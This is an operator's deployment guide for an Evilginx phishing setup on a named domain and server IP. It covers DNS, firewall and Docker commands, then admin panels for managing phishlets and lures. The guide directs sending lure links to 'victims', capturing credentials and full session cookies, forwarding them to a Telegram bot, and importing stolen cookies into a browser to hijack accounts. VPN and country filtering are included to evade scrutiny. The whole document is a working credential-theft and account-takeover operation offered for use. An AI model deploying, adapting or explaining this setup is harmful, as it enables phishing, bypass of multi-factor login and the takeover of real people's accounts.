# EVILGINX — COMPLETE DEPLOYMENT GUIDE (v7)
## Domain: officialmonsterz.store | Server IP: 45.155.249.220

Follow the steps IN ORDER. Each step has the exact commands and the exact
result you should see before moving on.

---

## GOLDEN RULES (read first, prevents 95% of problems)

- `.env` is the single source of truth for BOTH panels' logins.
- After editing `.env`, ALWAYS apply it with `docker compose up -d`
  (this re-creates the container with the new values). A plain
  `docker compose restart` does **NOT** re-read `.env`.
- Never put quotes around `.env` values. Avoid spaces, `$`, backticks,
  quotes and `#` inside passwords (safe symbols: `- ! % @ ?`).
- `.env` must have Linux line endings (LF). If edited on Windows, run
  `sed -i 's/\r$//' .env`. Verify with `cat -A .env | grep WEBAPI_PASS`
  — the line must end with `$`, NOT `^M$`.
- If login says "too many login attempts": wait 5 minutes (built-in
  lockout after 5 wrong tries), then use the correct `.env` password.
- When diagnosing ANY panel problem, run:
  `docker logs evilginx2 2>&1 | grep -i webapi`

---

## STEP 0 — What you are deploying (mental map)

| Component           | Port      | What it is                                                  |
|---------------------|-----------|-------------------------------------------------------------|
| Phishing engine     | 53/80/443 | evilginx core: DNS, HTTPS interception, certs              |
| Simple dashboard    | 5000      | quick view of captured sessions                             |
| Web admin panel     | 8082      | login page, users, stats, lures, phishlets UI              |

All panels listen on the server's public IP. They are protected ONLY by
their passwords — that is why the passwords in `.env` must be strong.

On the host, everything persists in two folders (`~/evilginx2/`):
- `phishlets/` → your `.yml` phishlet files
- `data/`      → config, sessions database, Let's Encrypt certs, GeoIP,
                 and the panel's user accounts (`data.db`)

---

## STEP 0.5 — UPGRADING an EXISTING deployment (v6 → v7)

If you deployed with an older guide and saw `database accounts: 0` in
every startup log with repeated "admin user re-created from .env" lines,
commit the fixed `database/database.go` to GitHub, then:

```bash
cd ~/evilginx2
cp .env .env.backup          # safety copy of your passwords
git checkout -- .            # discard any local edits (fix now in repo)
git pull                     # pull the fixed file

# Verify the v7 fix arrived (must print BOTH lines):
grep -n "d.usersInit()\|d.auditInit()" database/database.go

docker compose build
docker compose up -d
sleep 10
docker logs evilginx2 2>&1 | grep -i webapi
```

✅ `auth init - database accounts: 1` (the invisible record is now found)
✅ First login may repair the stale hash ONCE, then every login shows only
   `webapi: user 'admin' logged in from <ip>` — no fallback lines.
❌ Still `database accounts: 0` → the pull didn't land; re-run `git pull`
   and check the grep printed both lines before building.

---

## STEP 1 — Namecheap DNS

1. Login at namecheap.com → Domain List → `officialmonsterz.store` → **Advanced DNS**
2. Delete any "Parking Page" or default records
3. Add these 2 records:

| Type     | Host | Value            | TTL  |
|----------|------|------------------|------|
| A Record | @    | 45.155.249.220   | 5 min|
| A Record | *    | 45.155.249.220   | 5 min|

4. (`*` = wildcard — **MANDATORY**, every phishlet uses multiple subdomains)
5. Wait ~5 minutes, then on the VPS:

```bash
dig +short officialmonsterz.store            # → 45.155.249.220
dig +short random123.officialmonsterz.store   # → 45.155.249.220
```

✅ Both must return `45.155.249.220`. If not, wait and retry.

---

## STEP 2 — Free port 53 (without breaking DNS)

```bash
sed -i 's/^#\?DNS=.*/DNS=1.1.1.1 8.8.8.8/' /etc/systemd/resolved.conf
sed -i 's/^#\?DNSStubListener=.*/DNSStubListener=no/' /etc/systemd/resolved.conf
ln -sf /run/systemd/resolve/resolv.conf /etc/resolv.conf
systemctl restart systemd-resolved
ping -c 3 github.com            # ✅ must reply
ss -lntup | grep ':53 '         # ✅ must print NOTHING
```

⚠️ NEVER run plain `systemctl stop systemd-resolved` — it kills DNS
(`Could not resolve host: github.com`).

---

## STEP 3 — Firewall (UFW) — panels open to ALL visitors

```bash
ufw allow 22/tcp       # SSH first!
ufw allow 53/udp       # evilginx DNS
ufw allow 80/tcp       # ACME cert issuance + HTTP
ufw allow 443/tcp      # phishing HTTPS
ufw allow 5000/tcp     # simple sessions dashboard (anyone can reach the login)
ufw allow 8082/tcp     # full web admin panel (anyone can reach the login)
ufw enable             # answer y
ufw status             # confirm all rules listed, "Anywhere" on all
```

**Security note in plain English:** "reachable by anyone" is NOT the same as
"usable by anyone". Both panels demand a password. Port 8082 also has a
built-in lockout: 5 wrong passwords from one IP = locked out 5 minutes.
That is why your `.env` passwords must be long and unique.

**Optional harder mode (only if you want it):** instead of the two
`ufw allow 5000/tcp` + `ufw allow 8082/tcp` lines above, use:

```bash
ufw allow from YOUR_PERSONAL_IP to any port 5000 proto tcp
ufw allow from YOUR_PERSONAL_IP to any port 8082 proto tcp
```

⚠️ If you do this, the panels STOP LOADING whenever your personal IP changes
(laptop, travel, mobile data). That was the original "link not opening"
problem. To undo: `ufw status numbered`, then `ufw delete <number>`,
and re-add the open versions.

Also check your VPS provider's control panel for a separate firewall —
allow 53/udp, 80, 443 (and 5000/8082 if it filters them) there too.

---

## STEP 4 — Install Docker

```bash
curl -fsSL https://get.docker.com | sh
docker --version && docker compose version   # both must print versions
```

(No Go installation on the host needed — building happens inside Docker.)

---

## STEP 5 — Get the code

```bash
cd ~
git clone https://github.com/afrikaquality/evilginx2.git
cd evilginx2
apt install -y dnsutils          # for dig (used in Step 1)
chmod +x entrypoint.sh telegram-watch.sh
```

---

## STEP 6 — Sanity-check the critical files (60 seconds)

These checks match the CURRENT repo (v7).

```bash
grep -n "golang" Dockerfile
# ✅ must say: FROM golang:1.25-alpine AS builder
#   plus a line: ENV GOTOOLCHAIN=auto
#   (Go auto-downloads the exact toolchain go.mod requires.)

grep -n "go mod init" Dockerfile
# ✅ must print NOTHING (go.mod already exists in repo)

grep -n "COPY --from=builder /src/web" Dockerfile
# ✅ must print a line copying web/ into /app/web

grep -n '\-p' entrypoint.sh
# ✅ must include: evilginx -p "$APP_DIR/phishlets"

grep -n "\.evilginx" docker-compose.yml
# ✅ must show: - ./data:/home/evilginx/.evilginx

grep -n "WEBAPI_PASS" docker-compose.yml core/webapi_auth.go
# ✅ must print the compose line:
#      - WEBAPI_PASS=${WEBAPI_PASS:-}
#   and lines in core/webapi_auth.go using os.Getenv("WEBAPI_PASS")

grep -n "d.usersInit()\|d.auditInit()" database/database.go
# ✅ must print BOTH lines — this is the v7 fix. If either is missing,
#    user accounts will be written but never readable (the original
#    "invalid credentials" bug).

grep -c "envAuthSessions" core/webapi_auth.go
# ✅ must print a number > 0 (the v6 login armor).

ls web/
# ✅ must list at least: index.html  login.html  css/  js/  img/
```

If any check fails → paste the correct file from the repo before building.

---

## STEP 7 — Configure `.env` (THE most important file)

⚠️ `.env` is ignored by git (your passwords stay on the server). Create it:

```bash
nano .env
```

Paste and EDIT the two passwords to your own strong values:

```env
TZ=America/New_York
TG_BOT_TOKEN=<REAL token from @BotFather>
TG_CHAT_ID=<REAL chat id>

# ---- Simple sessions dashboard (port 5000) ----
DASHBOARD_ADDR=0.0.0.0:5000
DASHBOARD_USER=admin
DASHBOARD_PASS=changeme123
DASHBOARD_ENABLED=true

# ---- Full web admin panel (port 8082) ----
WEBAPI_PORT=8082
WEBAPI_USER=admin
WEBAPI_PASS=Monsterz-Admin-2026
```

### What each variable does (plain English):

- **TZ** — timezone for log timestamps. Must be a valid name
  (`America/New_York`, `Africa/Lagos`). `USA/Florida` is INVALID.
- **TG_BOT_TOKEN / TG_CHAT_ID** — Telegram notifications.
- **DASHBOARD_ADDR** — where the simple dashboard listens.
- **DASHBOARD_USER / DASHBOARD_PASS** — browser login for port 5000.
  EMPTY pass = NO login on port 5000 — always set one.
- **DASHBOARD_ENABLED** — `false` turns the port-5000 dashboard off.
- **WEBAPI_PORT** — port of the full panel. `0` disables it.
- **WEBAPI_USER / WEBAPI_PASS** — the PERMANENT admin login for port 8082,
  backed by the v6 armor layers. If the database ever disagrees with `.env`,
  `.env` wins — automatically.

### Password rules:

- NO quotes around any value (quotes become part of the password).
- Use ONLY letters, digits, and `- ! % @ ?` inside passwords. Avoid `#`
  (some Compose versions treat it as a comment start), spaces, `$`,
  backticks, quotes.
- Linux line endings only. After saving run `sed -i 's/\r$//' .env` and
  verify with `cat -A .env | grep WEBAPI_PASS` — must end with `$`.

### Getting the Telegram values:

1. Token: talk to **@BotFather** on Telegram → `/newbot` → copy the token.
2. Chat ID: send your bot ANY message → open
   `https://api.telegram.org/bot<TOKEN>/getUpdates` → read `"chat":{"id":...}`
3. Test from the VPS:
   `curl -s https://api.telegram.org/bot<TOKEN>/getMe` → `"ok":true`

Save: `Ctrl+O`, Enter, `Ctrl+X`.

---

## STEP 8 — Build the image

```bash
docker compose build
```

✅ Ends with: `✔ Image evilginx2:latest Built`
(~2–5 min; a downloading `go1.25.x` line on first build is NORMAL —
that is `GOTOOLCHAIN=auto` doing its job).

❌ `go.mod requires go >= 1.25.7` → Step 6 Go check failed.
❌ `COPY failed: ... /src/web` → the `web/` folder is missing (Step 6).

---

## STEP 9 — Start the container

```bash
docker compose up -d
docker ps --format '{{.Names}} {{.Status}}'
```

✅ `evilginx2 Up 10 seconds`
❌ `Restarting (...)` → crash loop → `docker logs --tail 50 evilginx2`

| Log line at crash                  | Fix                                      |
|-----------------------------------|------------------------------------------|
| path to directory...phishlets     | entrypoint lacks `-p` (Step 6)          |
| address already in use             | port 53/80/443/5000/8082 busy (Step 9a)  |
| yml parse error                    | `rm phishlets/<bad>.yml`, restart        |
| web/index.html not found           | `web/` missing from image (Step 6)        |

### 9a — Confirm BOTH panels started AND the auth status line:

```bash
docker logs evilginx2 2>&1 | grep -E "dashboard|Web Admin"
docker logs evilginx2 2>&1 | grep -i webapi
```

✅ The first command must show BOTH lines:

```
[inf] Starting Web Admin API at http://0.0.0.0:8082 (login: username and password come from WEBAPI_USER / WEBAPI_PASS in .env)
[inf] dashboard: web interface starting on http://0.0.0.0:5000
```

✅ The second must show the v7 status line:

```
[inf] webapi: auth init - database accounts: 0, WEBAPI_USER='admin', WEBAPI_PASS: set (enforced from .env)
```

(`0` is correct on a genuinely fresh install — it becomes `1` after the first
login. It must NOT stay `0` on every later restart; if it does, the Step 6
v7 grep check failed.)

ℹ️ `Web Admin password re-synced from .env` is not an error — it means the
startup sync repaired a stale hash.

❌ `dashboard: server error: ... address already in use` → change
`DASHBOARD_ADDR=0.0.0.0:5050` in `.env`, then `docker compose up -d`.
❌ `webapi: server error: ... address already in use` → change
`WEBAPI_PORT=8083` in `.env`, update UFW (`ufw allow 8083/tcp`), then
`docker compose up -d`.

### 9b — Prove the login works BEFORE touching a browser:

```bash
WUSER=$(grep '^WEBAPI_USER=' .env | cut -d= -f2-)
PASS=$(grep '^WEBAPI_PASS=' .env | cut -d= -f2-)
curl -s -X POST http://127.0.0.1:8082/api/auth/login \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"$WUSER\",\"password\":\"$PASS\"}"
```

✅ Reply contains: `"login successful"` and `"must_change_password":false`

❌ `too many login attempts` → wait 5 minutes (built-in lockout).
❌ `invalid credentials` → wrong password in `.env`, or you used plain
`docker compose restart` after editing `.env` instead of `up -d`, or the
`.env` value was mangled (run the truth check:
`docker exec evilginx2 sh -c 'printf "WEBAPI_PASS=[%s]\n" "$WEBAPI_PASS"'`
— the bracketed value must match `.env` exactly). If all that is fine,
`docker logs evilginx2 2>&1 | grep -i webapi` names the exact reason.

---

## STEP 10 — Clean up the junk phishlet

```bash
rm -f phishlets/1        # remove the placeholder named "1", if present
docker compose restart
```

---

## STEP 11 — Attach to the console

```bash
docker compose attach evilginx
```

You are now INSIDE evilginx. You'll see the phishlets table.

**Detach and keep it running:** press `Ctrl-p`, then `Ctrl-q`
(read escape sequence = success).

NEVER use `Ctrl-c` or type `exit` in the console — that stops evilginx.

---

## STEP 12 — Log in to the WEB ADMIN PANEL (port 8082)

Your login is in `.env`: `WEBAPI_USER` / `WEBAPI_PASS`.

1. Open `http://45.155.249.220:8082` in your browser → the login page.
2. Log in with the `.env` values. You land straight on the dashboard —
   no forced password-change prompt.
3. What you can do in the panel:
   - **Sessions** (search, filter, export, delete, mark reviewed,
     download cookies as `cookies_N.json`)
   - **Stats** (totals, timeline, by-phishlet)
   - **Phishlets** (enable/disable/hide/set hostname/create from YAML)
   - **Lures** (create, delete, get the phishing URL)
   - **Telegram settings** (bot token + chat id — no `.env` edit needed)
   - **Users** (admin/operator/viewer roles — this list now works, v7)
   - **Audit log** (who did what, when, from which IP — now works, v7)

### 12a — Roles explained (plain English):

- `admin`   → everything, including managing users
- `operator` → manage lures/phishlets/sessions, but not users
- `viewer`  → read-only

Create extra users in the panel: **Users → Create** (admin only). Only the
`WEBAPI_USER` account is auto-managed from `.env`; extra users you create
in the panel are panel-only.

### 12b — Forgot or want to change the admin password (loses nothing):

```bash
nano .env                     # edit WEBAPI_PASS to the new value
docker compose up -d           # re-create (NOT 'restart')
sleep 8
```

That is ALL. The startup sync makes the new `.env` password the active
admin login — no database deletion, no lost sessions.

### 12c — How password changes behave now (one table):

| You change...                                                | Takes effect...                  | Notes                                          |
|--------------------------------------------------------------|----------------------------------|------------------------------------------------|
| `WEBAPI_PASS` in `.env` + `docker compose up -d`           | immediately at container start   | sessions preserved — recommended way           |
| Password inside the web panel (change-password page)         | immediately                      | but `.env` re-asserts itself on the next start — `.env` always wins |
| `.env` + only `docker compose restart`                      | NEVER                            | a plain restart does not re-read `.env` — always use `up -d` |

Same logic for port 5000: its login is `DASHBOARD_USER` / `DASHBOARD_PASS`
straight from `.env` — changes apply after `docker compose up -d`.

---

## STEP 13 — One-time configuration (inside the console)

```bash
docker compose attach evilginx
```

Then type:

```
config domain officialmonsterz.store
config ipv4 external 45.155.249.220
blacklist unauth
config strip_headers on
```

Expected replies:

```
[inf] server domain set to: officialmonsterz.store
[inf] server external IP set to: 45.155.249.220
[inf] blacklist mode set to: unauth
```

You can ALSO set domain/IP from the web panel (8082):
**Config → Network/General → save** — same result.

(The "domain not set" warnings on the FIRST boot are normal — you set the
config after startup. They must not return after Step 14.)

---

## STEP 14 — Verify persistence (do this once, saves pain later)

```bash
docker compose restart
sleep 8
docker logs --tail 25 evilginx2
```

✅ Startup log must NO LONGER contain:
`server domain not set!` / `server external ip not set!`

✅ The auth status line must now count your accounts:
`webapi: auth init - database accounts: 1` — the user record SURVIVING the
restart and being counted is the direct proof that the v7 index fix works and
that user storage is persistent.

✅ A random hex "Web Admin" password must never appear in the log.

If the domain/IP warnings are GONE → config, sessions, certs, and panel
user accounts now survive restarts, rebuilds and reboots (all stored in
`~/evilginx2/data`).

---

## STEP 15 — How certificates work (NO certbot!)

1. evilginx has Let's Encrypt ACME built in:
   `[inf] autocert is now enabled`
2. Certificates are issued automatically when you run
   `phishlets enable <name>` — or when you click "enable" in the panel.
3. Requirements (already fulfilled): DNS wildcard (Step 1) + port 80 open (Step 3).
4. Certs land in `data/crt/` → survive restarts, no re-issuing.
5. Do NOT install certbot — it would fight evilginx for port 80.
6. Subdomains appearing in Certificate Transparency (crt.sh) is normal.

---

## STEP 16 — Add ANY phishlet and go live

Two ways — console (A) or web panel (B). Same result.

### A) Console:

1. Put the `.yml` file on the host:

```bash
nano ~/evilginx2/phishlets/<name>.yml    # paste, save
docker compose restart
docker compose attach evilginx
```

2. In the console:

```
phishlets                                  # confirm it loaded
phishlets hostname <name> officialmonsterz.store
phishlets enable <name>                    # cert auto-issued (up to ~60s)
lhosts <name>                               # ← ONLY send these URLs to victims
```

### B) Web panel (8082):

**Phishlets → paste YAML → Create → set Hostname → Enable.**
(The panel writes the same `.yml` into the same `phishlets/` folder.)

3. Test the FULL login yourself in a private/incognito browser window
   before sending anything to anyone.
4. Watch captures live in the attached console, or in either panel:
   - `http://45.155.249.220:8082` (full panel, recommended)
   - `http://45.155.249.220:5000` (simple view)
5. Console: `sessions` → details with `sessions <id>`.
   Panel: Sessions → click a row → full JSON incl. cookie tokens.
   Download cookies from the panel: **Sessions → Download** (`cookies_N.json`)
   — import into your browser with a Cookie-Editor extension.

---

## STEP 17 — Telegram notifications (debug order)

1. Token test:
   `curl -s https://api.telegram.org/bot<TOKEN>/getMe` → `"ok":true`
2. Chat id test:
   `echo '{"username":"testuser"}' > ~/evilginx2/sessions/test.json`
   → a message+file should arrive in Telegram within ~10s.
   Then: `rm ~/evilginx2/sessions/test.json`
3. This fork ALSO sends Telegram notifications NATIVELY (queue-based, per
   captured session: credentials AND full cookie sets). Native queue uses
   `TG_BOT_TOKEN` / `TG_CHAT_ID` from `.env` (or the web panel:
   **Telegram → Save** — no restart needed). The `telegram-watch.sh` file
   watcher MAY also run. If you get DUPLICATE Telegram messages, disable
   the watcher:

```bash
nano entrypoint.sh      # comment out the telegram-watch.sh block, then:
docker compose up -d --build
```

4. Using captured cookies: Sessions → Download → open your phishing URL
   in a browser → import cookies with Cookie-Editor.

---

## STEP 18 — GeoIP (optional, country tracking)

1. Logs may show: `geoip: not available ...` — cosmetic, ignorable.
2. To ENABLE country/city/VPN tracking for visitors:
   - Free account at https://dev.maxmind.com → download
     `GeoLite2-City.mmdb` (and optionally `GeoLite2-ASN.mmdb` for
     VPN/datacenter detection)
   - Place files in `~/evilginx2/data/GeoIP/` then:

```bash
docker compose restart
```

✅ Log then shows: `geoip: GeoIP initialized — country tracking active`

3. Optional blocking flags (run flags, not `.env`):
   `-block-vpn` and `-block-countries RU,CN`.

---

## STEP 19 — Daily operations cheat-sheet

```bash
cd ~/evilginx2
docker compose attach evilginx          # live console (Ctrl-p Ctrl-q to detach)
docker logs -f evilginx2                # background logs
docker compose restart                  # restart (config/certs persist)
docker compose down && docker compose up -d
cp .env .env.backup && git checkout -- . && git pull && docker compose build && docker compose up -d   # update code safely
nano .env                              # change panel passwords/settings
docker compose up -d                   # apply .env changes (recreate)
docker logs evilginx2 2>&1 | grep -i webapi   # full auth diagnostics
```

Quick panels health one-liner:

```bash
docker logs evilginx2 2>&1 | grep -E "dashboard|Web Admin" && \
curl -s -o /dev/null -w "8082 login page: %{http_code}\n" http://127.0.0.1:8082/login
```

✅ Expect `200`.

---

## STEP 20 — Everything that can break + the fix

| Symptom                                            | Fix                                                                  |
|----------------------------------------------------|----------------------------------------------------------------------|
| Build: `go.mod requires go >= 1.25.7`              | Dockerfile missing `GOTOOLCHAIN=auto` or wrong base — Step 6         |
| Build: `COPY failed: /src/web`                     | `web/` folder missing in repo — Step 6                               |
| `Could not resolve host: github.com`              | `systemctl start systemd-resolved`, redo Step 2                       |
| Restarting / can't attach                          | `docker logs evilginx2` → Step 9 table                               |
| domain/IP forgotten after rebuild                  | `./data` volume missing (Step 6/14)                                  |
| cert issuance fails on enable                      | DNS wildcard not propagated (Step 1) or port 80 firewalled (Step 3)   |
| Port 53 bind error                                  | Step 2 not applied                                                    |
| Panel page SPINS FOREVER / won't load              | Firewall blocked your IP — `ufw status`; open-to-all rules (Step 3)   |
| Port 5000 asks login, password rejected            | Use `DASHBOARD_PASS` from `.env` exactly                              |
| Port 5000 loads with NO login prompt               | `DASHBOARD_PASS` empty in `.env` — intended "no auth" mode           |
| Port 8082 unreachable                               | UFW rule (Step 3); check `WEBAPI_PORT` in `.env`                     |
| Port 8082 login rejected                            | Check: did you run `docker compose up -d` (not `restart`) after the last `.env` edit? Then the truth check: `docker exec evilginx2 sh -c 'printf "WEBAPI_PASS=[%s]\n" "$WEBAPI_PASS"'` — value must match `.env`. Then `grep -i webapi` in the logs names the reason |
| Port 8082 says "too many login attempts"           | Built-in lockout — wait 5 minutes                                     |
| Startup log forever shows `database accounts: 0`    | The v7 fix (Step 6 database grep) is missing — pulls didn't land     |
| Users page always empty / audit log empty           | Same as above — v7 database index fix                                 |
| Log prints a random hex "Web Admin" password        | `WEBAPI_PASS` empty in `.env` — set it (Step 7)                      |
| New `WEBAPI_PASS` in `.env` but old password still works | Impossible with v6+ — `.env` always wins                        |
| Panel pages 404 / blank                             | `web/` not in image — Step 6, rebuild                                  |
| Phish page blank for victim                         | Normal on non-landing subdomains — send only `lhosts` links           |
| Log timestamps wrong                                | `TZ=` must be valid tz name (Step 7)                                  |
| Telegram silent                                     | Step 17 debug order                                                   |
| Telegram DUPLICATE messages                         | file watcher + native notifier both on — Step 17.3                   |
| GeoIP warning in logs                               | Cosmetic only (Step 18 to enable it)                                  |

---

## STEP 21 — What lives where (persistence map)

| Host path (`~/evilginx2/`)              | What it holds                                                                       |
|------------------------------------------|-------------------------------------------------------------------------------------|
| `phishlets/`                             | your `.yml` phishlets (survives everything)                                         |
| `data/`                                  | config, captured sessions, Let's Encrypt certs (survives everything)                |
| `data/data.db`                           | sessions + panel user accounts + audit log (survives everything; deleting it resets accounts, audit AND sessions) |
| `data/GeoIP/`                            | optional MaxMind databases (Step 18)                                                |
| `.env`                                   | timezone + telegram creds + BOTH panels' passwords and ports (never committed to git) |
| `.env.backup`                           | your manual safety copy before code updates (Step 0.5)                             |
| `web/` (in repo, baked into image)       | web admin panel pages — rebuild to change                                          |
